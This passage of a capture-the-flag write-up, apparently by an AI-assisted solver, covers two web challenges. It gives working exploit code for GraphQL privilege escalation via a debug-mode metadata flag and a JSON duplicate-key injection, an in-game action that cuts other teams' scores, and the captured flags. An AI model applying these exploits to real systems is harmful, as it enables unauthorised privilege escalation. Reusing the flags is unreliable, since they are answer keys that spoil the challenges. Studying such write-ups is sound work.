**What I tried**

1. Introspection on `/graphql` revealed schema:
   - Query: `me`, `companySecret` ("Access Denied: Managers Only"), `debugSqlQuery`, `internalLogViewer(date,file)`, `adminPanelConfig(token)`, `serverTime`, `listActiveSessions(filter)`, `systemVersion`.
   - Mutation: `updateMetadata(metadataJson: String!)`, `promoteToManager`, `resetPassword`, `uploadAvatar`, `legacyLogin`.
2. Queried `me` with guest session: `User: guest_employee | Role: EMPLOYEE | Metadata: {"theme": "light", "notifications": true}`. `companySecret` denied (Managers Only).
3. `promoteToManager` denied: "Unauthorized: You must be a Manager or in Debug Mode." `updateMetadata` validates allowed keys: `['theme','notifications','debug_mode']`.
4. Set debug mode via allowed key: `updateMetadata(metadataJson:"{\"theme\":\"dark\",\"debug_mode\":true}")` -> ok (metadata updated in session). Then `promoteToManager` succeeded (debug mode satisfied auth check) -> role became `MANAGER`.
5. Queried `companySecret` as MANAGER -> flag.

**How I checked the result**

- Working directory: `/Users/itz_sour4v/CODING/MyCTFAI/Round-2`
- Recon: `curl http://34.100.195.217:8083/` (landing + cookie); probe common paths; `POST /graphql` introspection.
- Exploit:
  - `python3 challenges/Aetherion/solve_aetherion.py`
  - Final query returned: `"companySecret":"Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}"` (with role MANAGER).

**Supporting files**

- Solver: [`challenges/Aetherion/solve_aetherion.py`](challenges/Aetherion/solve_aetherion.py)
- Key code:
  ```python
  s.post(BASE, json={"query": '{ me }'})  # guest EMPLOYEE session
  s.post(BASE, json={"query": 'mutation{updateMetadata(metadataJson:"{\\"debug_mode\\":true,\\"theme\\":\\"dark\\"}"){ok}}'})
  s.post(BASE, json={"query": 'mutation{promoteToManager{newRole}}'})  # allowed in debug mode
  r = s.post(BASE, json={"query": '{ companySecret }'})  # -> flag (Managers only)
  ```

### 404 (web)

**What I noticed**

- Category/prompt: `web/404` (Shaastra, 201 pts). "Someone sent you this link. It leads nowhere... or does it? Keep your team token handy. Everything here is fictional..." URL `http://34.100.195.217:8082`. Flag format `Shaastra{...}`.
- Page is a custom 404 with a "Report this broken link" form. JS (inline + `/static/triage.js`): posts `{message}` to `/api/report` with `X-Team-Token`; if response has `staff{vault,app}` it stores vault and loads triage UI (`/api/vault/me|snapshot|ruin|unhide`). Triage rules (from /api/vault/me): ruin >=2 (max 4) other teams to unhide your own flag; ruined team's solve worth 50%; self-ruin allowed.

**What I tried**

1. Confirmed normal report with provided team token (`X-Team-Token: <user token>`) returns `status: received`, public ticket, no staff vault.
2. The form says "tickets are filed as JSON" and server echoes `raw`/parsed `ticket`. Tried injecting duplicate JSON key by crafting `message` as `hello","visibility":"internal","note":"hello` so the server-built JSON becomes `{"reporter":"Lesgo","visibility":"public","note":"hello","visibility":"internal","note":"hello"}`.
3. Server parsed the JSON (last-wins -> `visibility: internal`) and escalated: response `status: escalated` with `staff.vault` token and `staff.app=/static/triage.js`. (Normal `visibility` fields in body were ignored; the injection via message worked.)
4. With `X-Team-Token` + `X-Vault` (staff vault): `/api/vault/me` showed our team (Lesgo) can_unhide false, count 0. `/api/vault/snapshot` listed teams. Ruined 2 unruined teams via `/api/vault/ruin` (cost them 50%, no penalty to us as they weren't already ruined) -> `can_unhide: true`.
5. Called `/api/vault/unhide` -> got our flag.

**How I checked the result**

- Working directory: `/Users/itz_sour4v/CODING/MyCTFAI/Round-2`
- Recon: `curl http://34.100.195.217:8082/` (page source), `curl /static/triage.js`.
- Exploit:
  - `python3 challenges/web404/solve_404.py '<TEAM_TOKEN>'` (uses the team token provided by user)
  - Output: `{"flag": "Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}", "ok": true}`

**Supporting files**

- Solver: [`challenges/web404/solve_404.py`](challenges/web404/solve_404.py)
- Key code:
  ```python
  # JSON key-injection via message -> server parses duplicate visibility as internal
  payload = {"message": 'hello","visibility":"internal","note":"hello'}
  j = s.post(BASE+"/api/report", headers={"X-Team-Token": token}, json=payload).json()
  vault = j["staff"]["vault"]  # escalated
  # ruin 2 others then unhide
  s.post(BASE+"/api/vault/ruin", headers={**h,"X-Vault":vault}, json={"target": other_id})
  s.post(BASE+"/api/vault/unhide", headers={**h,"X-Vault":vault}, json={})
  ```
